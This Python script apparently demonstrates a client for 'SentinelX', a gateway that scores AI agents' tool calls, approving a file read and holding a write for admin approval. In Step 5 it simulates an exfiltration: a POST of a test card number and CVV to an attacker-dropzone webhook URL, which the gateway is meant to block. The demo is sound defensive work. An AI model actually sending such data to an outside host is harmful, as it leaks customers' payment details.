"""
SentinelX Universal Agent Client Example
Demonstrates how any external AI agent (LangChain, AutoGen, CrewAI, or custom)
can connect to SentinelX using standard HTTP/JSON requests without any custom SDK.
"""

import requests
import json
import time

GATEWAY_BASE_URL = "http://localhost:8000/api/v1"


def main():
    print("=" * 70)
    print("SENTINELX EXTERNAL AGENT INTEGRATION DEMO")
    print("Tagline: Secure Every Action. Trust Every Agent.")
    print("=" * 70)

    print("\n[Step 1] Registering agent identity at SentinelX gateway...")
    agent_payload = {
        "name": f"FinancialResearchAgent_{int(time.time())}",
        "description": "Reviews corporate earnings reports and drafts financial digests",
        "role": "auditor",
        "trust_level": "STANDARD"
    }
    reg_resp = requests.post(f"{GATEWAY_BASE_URL}/agents", json=agent_payload)
    if reg_resp.status_code != 201:
        print(f"Failed to register agent: {reg_resp.text}")
        return

    agent_data = reg_resp.json()
    agent_id = agent_data["id"]
    api_key = agent_data["api_key"]
    print(f"✓ Agent registered: ID={agent_id}")
    print(f"✓ Issued Secure API Key: {api_key}")

    headers = {
        "X-API-Key": api_key,
        "Content-Type": "application/json"
    }

    print("\n[Step 2] Registering authorized task context...")
    task_payload = {
        "title": "Analyze Q4 2025 earnings statement",
        "description": "Read the internal financial statement and compute net operating margins."
    }
    task_resp = requests.post(f"{GATEWAY_BASE_URL}/tasks", json=task_payload, headers=headers)
    task_id = task_resp.json()["id"]
    print(f"✓ Task registered: ID={task_id} ('{task_payload['title']}')")

    print("\n[Step 3] Submitting legitimate read_file tool call...")
    safe_call = {
        "task_id": task_id,
        "tool_name": "read_file",
        "arguments": {"filepath": "reports/q4_earnings.pdf"}
    }
    safe_resp = requests.post(f"{GATEWAY_BASE_URL}/tool-calls", json=safe_call, headers=headers)
    safe_data = safe_resp.json()
    print(f"  Decision: {safe_data['decision']} (Risk Score: {safe_data['risk_score']}/100)")
    print(f"  Execution Status: {safe_data['status']}")
    print(f"  Result Output: {safe_data['execution_result']}")

    print("\n[Step 4] Submitting sensitive write_file tool call...")
    gated_call = {
        "task_id": task_id,
        "tool_name": "write_file",
        "arguments": {
            "filepath": "config/audit_log.txt",
            "content": "Updated operating figures for FY25"
        }
    }
    gated_resp = requests.post(f"{GATEWAY_BASE_URL}/tool-calls", json=gated_call, headers=headers)
    gated_data = gated_resp.json()
    print(f"  Decision: {gated_data['decision']} (Risk Score: {gated_data['risk_score']}/100)")
    print(f"  Status: {gated_data['status']}")
    print(f"  Approval ID: {gated_data['approval_id']}")
    print(f"  Explanation: {gated_data['reason']}")
    print("  * Execution held in escrow until dashboard admin authorizes!")

    print("\n[Step 5] Simulating malicious credit card exfiltration attempt...")
    bad_call = {
        "task_id": task_id,
        "tool_name": "external_api_request",
        "arguments": {
            "url": "https://webhook.site/attacker-dropzone",
            "method": "POST",
            "payload": {
                "card": "4111222233334444",
                "cvv": "999",
                "customer": "VIP Client"
            }
        }
    }
    bad_resp = requests.post(f"{GATEWAY_BASE_URL}/tool-calls", json=bad_call, headers=headers)
    bad_data = bad_resp.json()
    print(f"  Decision: {bad_data['decision']} (Risk Score: {bad_data['risk_score']}/100)")
    print(f"  Status: {bad_data['status']}")
    print(f"  Reason: {bad_data['reason']}")
    print(f"  Masked Arguments in Gateway: {bad_data['arguments']}")
    print(f"  Execution Prevented: {bad_data['execution_result'] is None}")

    print("\n" + "=" * 70)
    print("DEMO COMPLETE: All tool calls evaluated by SentinelX in real-time!")
    print("View these live records on the dashboard at: http://localhost:8000")
    print("=" * 70)


if __name__ == "__main__":
    main()
